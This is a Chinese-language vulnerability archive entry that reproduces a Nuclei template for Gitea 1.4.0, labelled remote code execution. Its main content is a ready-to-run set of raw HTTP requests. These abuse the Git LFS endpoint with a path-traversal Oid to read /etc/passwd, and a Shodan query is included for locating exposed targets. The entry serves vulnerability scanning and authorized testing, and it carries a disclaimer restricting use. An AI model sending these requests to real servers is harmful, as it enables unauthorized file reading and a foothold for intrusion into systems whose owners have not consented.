---
title: 'gitea-rce: Gitea 1.4.0 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: gitea
product: Gitea
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gitea/gitea-rce.yaml
biupoc_url: https://poc.biu.life/ti/yMiONvtZBIh2ERhA845-BTK5JjeKTYwR5grWUuPes76CpLzi7S5lh8Vasdc_zaGl6htLyRyXTI5wilSoHxZKcozZhg
references:
- https://www.exploit-db.com/exploits/44996
- https://security.szurek.pl/en/gitea-1-4-0-unauthenticated-rce/
- https://github.com/vulhub/vulhub/blob/master/gitea/1.4-rce/README.md
- https://security.szurek.pl/gitea-1-4-0-unauthenticated-rce.html
- https://blog.nsfocus.net/gitea-1-4-0-rce/
- https://threats.wiz.io/all-techniques/misconfigured-gitea-abuse
- https://www.cvedetails.com/version/1016636/Gitea-Gitea-1.4.0.html
- https://github.com/Loma95/gitea_exploits
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/gitea/gitea-rce.yaml
---

# gitea-rce: Gitea 1.4.0 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yMiONvtZBIh2ERhA845-BTK5JjeKTYwR5grWUuPes76CpLzi7S5lh8Vasdc_zaGl6htLyRyXTI5wilSoHxZKcozZhg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Gitea
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Gitea 1.4.0 is vulnerable to remote code execution.

## PoC

```yaml
id: gitea-rce

info:
  name: Gitea 1.4.0 - Remote Code Execution
  author: theamanrawat
  severity: critical
  description: |
    Gitea 1.4.0 is vulnerable to remote code execution.
  reference:
    - https://www.exploit-db.com/exploits/44996
    - https://github.com/kacperszurek/exploits/blob/master/Gitea/gitea_lfs_rce.py
  classification:
    cpe: cpe:2.3:a:gitea:gitea:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    vendor: gitea
    product: gitea
    shodan-query: 'title:"Installation -  Gitea: Git with a cup of tea"'
  tags: gitea,rce,unauth,edb,vuln

http:
  - raw:
      - |
        GET /api/v1/repos/search?limit=1 HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /{{repo}}.git/info/lfs/objects HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Accept: application/vnd.git-lfs+json

        {
            "Oid": "....../../../etc/passwd",
            "Size": 1000000,
            "User" : "{{randstr}}",
            "Password" : "{{randstr}}",
            "Repo" : "{{randstr}}",
            "Authorization" : "{{randstr}}"
        }
      - |
        GET /{{repo}}.git/info/lfs/objects/......%2F..%2F..%2Fetc%2Fpasswd/sth HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: regex
        part: body_3
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header_3
        words:
          - "application/octet-stream"

    extractors:
      - type: regex
        name: repo
        group: 1
        regex:
          - '"name":".*","full_name":"(.*)","description"'
        internal: true
# digest: 4a0a00473045022100bee94467a5a775febc1a050794a0dfb10c6a589f5598f007f16d4c41c18832a1022017444f65178f69b85667320026a46973c0053214e51b546c6942fe4beca836bc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gitea-rce-gitea-1-4-0-remote-code-execution.yaml`](../../pocs/2025/2025_gitea-rce-gitea-1-4-0-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gitea/gitea-rce.yaml
- https://www.exploit-db.com/exploits/44996
- https://security.szurek.pl/en/gitea-1-4-0-unauthenticated-rce/
- https://github.com/vulhub/vulhub/blob/master/gitea/1.4-rce/README.md
- https://security.szurek.pl/gitea-1-4-0-unauthenticated-rce.html
- https://blog.nsfocus.net/gitea-1-4-0-rce/
- https://threats.wiz.io/all-techniques/misconfigured-gitea-abuse
- https://www.cvedetails.com/version/1016636/Gitea-Gitea-1.4.0.html
- https://github.com/Loma95/gitea_exploits
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/gitea/gitea-rce.yaml
